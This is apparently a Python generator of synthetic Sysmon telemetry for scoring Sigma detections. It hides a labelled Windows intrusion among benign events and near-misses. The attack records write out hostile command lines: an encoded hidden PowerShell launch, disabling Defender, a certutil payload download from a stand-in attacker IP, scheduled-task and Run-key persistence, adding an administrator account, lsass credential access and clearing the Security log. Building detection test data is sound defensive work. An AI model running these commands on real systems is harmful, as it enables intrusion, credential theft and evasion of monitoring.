"""Synthetic Windows/Sysmon telemetry with a labelled intrusion hidden in normal activity.

Everything here is invented: documentation IP 203.0.113.45, fake host WS01, fake user. Attack events carry a
"_truth" field (the ATT&CK technique), which the Sigma engine ignores; it exists so detections can be scored.
One attack step (SMB admin share, T1021.002) has no rule on purpose, so the coverage report shows a real gap.

Usage:  python3 windows_scenario.py events.jsonl
"""
import base64
import json
import random
import sys
from datetime import datetime, timedelta

HOST = "WS01"
USER = "CORP\\jsmith"
BASE = datetime(2026, 11, 1, 9, 0, 0)
SYSTEM32 = "C:\\Windows\\System32\\"
OFFICE = "C:\\Program Files\\Microsoft Office\\root\\Office16\\"
ATTACKER_IP = "203.0.113.45"

_pid = [1000]


def _stamp(seconds):
    return (BASE + timedelta(seconds=seconds)).strftime("%Y-%m-%d %H:%M:%S.000")


def _next_pid():
    _pid[0] += 4
    return _pid[0]


def proc(sec, image, cmd, parent, user=USER, truth=None):
    ev = dict(EventID=1, UtcTime=_stamp(sec), Computer=HOST, User=user, ProcessId=_next_pid(), Image=image,
              CommandLine=cmd, ParentImage=parent, ParentCommandLine=parent.split("\\")[-1])
    if truth:
        ev["_truth"] = truth
    return ev


def registry(sec, image, target, details, truth=None):
    ev = dict(EventID=13, UtcTime=_stamp(sec), Computer=HOST, EventType="SetValue", Image=image,
              TargetObject=target, Details=details)
    if truth:
        ev["_truth"] = truth
    return ev


def access(sec, source, target, granted, truth=None):
    ev = dict(EventID=10, UtcTime=_stamp(sec), Computer=HOST, SourceImage=source, TargetImage=target, GrantedAccess=granted)
    if truth:
        ev["_truth"] = truth
    return ev


def network(sec, image, ip, port):
    return dict(EventID=3, UtcTime=_stamp(sec), Computer=HOST, Image=image, DestinationIp=ip, DestinationPort=port, Protocol="tcp")


def _benign():
    """Normal activity, including near-misses that look like attacks but are not."""
    rng = random.Random(7)
    ev = []
    for i in range(30):  # ordinary browsing and services
        t = rng.randint(0, 3 * 3600)
        if i % 3:
            ev.append(proc(t, "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "chrome.exe --type=renderer", "C:\\Windows\\explorer.exe"))
        else:
            ev.append(proc(t, SYSTEM32 + "svchost.exe", "svchost.exe -k netsvcs", SYSTEM32 + "services.exe", user="NT AUTHORITY\\SYSTEM"))
        ev.append(network(t + 1, "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", f"198.51.100.{rng.randint(1, 200)}", 443))
    near_misses = [
        proc(1200, "C:\\Windows\\splwow64.exe", "splwow64.exe 8192", OFFICE + "WINWORD.EXE"),
        proc(1500, SYSTEM32 + "WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -ExecutionPolicy Bypass -File C:\\Scripts\\backup.ps1", SYSTEM32 + "cmd.exe"),
        proc(1600, SYSTEM32 + "schtasks.exe", "schtasks.exe /query /fo LIST", SYSTEM32 + "cmd.exe"),
        proc(1700, SYSTEM32 + "certutil.exe", "certutil.exe -hashfile C:\\Temp\\setup.exe SHA256", SYSTEM32 + "cmd.exe"),
        proc(1800, SYSTEM32 + "net.exe", "net user", SYSTEM32 + "cmd.exe"),
        proc(1850, SYSTEM32 + "net.exe", "net use Z: \\\\FS01\\share", SYSTEM32 + "cmd.exe"),
        proc(1900, SYSTEM32 + "wevtutil.exe", "wevtutil.exe qe Security /c:5 /f:text", SYSTEM32 + "cmd.exe"),
        registry(2000, "C:\\Windows\\explorer.exe", "HKU\\S-1-5-21-1\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RecentDocs\\.docx", "Binary Data"),
        access(2100, "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.2309.6-0\\MsMpEng.exe", SYSTEM32 + "lsass.exe", "0x1410"),
        access(2200, SYSTEM32 + "svchost.exe", SYSTEM32 + "lsass.exe", "0x1010"),
        access(2300, SYSTEM32 + "taskmgr.exe", SYSTEM32 + "lsass.exe", "0x1000"),
    ]
    return ev + near_misses


def _attack():
    enc = base64.b64encode("Write-Output 'lab-sample'".encode("utf-16le")).decode()  # harmless placeholder payload
    ps = SYSTEM32 + "WindowsPowerShell\\v1.0\\powershell.exe"
    cmd = SYSTEM32 + "cmd.exe"
    drop = "C:\\Users\\Public\\p.exe"
    t = 2460  # about 09:41
    return [
        proc(t, cmd, f"cmd.exe /c powershell -nop -w hidden -enc {enc}", OFFICE + "WINWORD.EXE", truth="T1204.002"),
        proc(t + 2, ps, f"powershell -nop -w hidden -enc {enc}", cmd, truth="T1059.001"),
        proc(t + 60, ps, 'powershell.exe -Command "Set-MpPreference -DisableRealtimeMonitoring $true"', cmd, truth="T1562.001"),
        proc(t + 120, SYSTEM32 + "certutil.exe", f"certutil.exe -urlcache -split -f http://{ATTACKER_IP}:8080/p.exe {drop}", ps, truth="T1105"),
        proc(t + 180, SYSTEM32 + "schtasks.exe", f'schtasks.exe /create /tn "Updater" /tr {drop} /sc onlogon /ru SYSTEM', ps, truth="T1053.005"),
        registry(t + 210, ps, "HKU\\S-1-5-21-1\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater", drop, truth="T1547.001"),
        proc(t + 300, SYSTEM32 + "net.exe", "net user svc_helper Passw0rd! /add", ps, truth="T1136.001"),
        proc(t + 320, SYSTEM32 + "net.exe", "net localgroup administrators svc_helper /add", ps, truth="T1098"),
        access(t + 540, drop, SYSTEM32 + "lsass.exe", "0x1fffff", truth="T1003.001"),
        proc(t + 840, SYSTEM32 + "net.exe", "net use \\\\FS01\\C$ /user:CORP\\svc_helper Passw0rd!", ps, truth="T1021.002"),  # no rule: a deliberate gap
        proc(t + 1260, SYSTEM32 + "wevtutil.exe", "wevtutil.exe cl Security", ps, truth="T1070.001"),
    ]


def build_scenario():
    _pid[0] = 1000  # same process IDs on every build, so results are reproducible
    events = _benign() + _attack()
    return sorted(events, key=lambda e: e["UtcTime"])


def write_jsonl(path, events=None):
    with open(path, "w") as f:
        for e in events or build_scenario():
            f.write(json.dumps(e) + "\n")


if __name__ == "__main__":
    out = sys.argv[1] if len(sys.argv) > 1 else "events.jsonl"
    write_jsonl(out)
    print(f"wrote {out}")
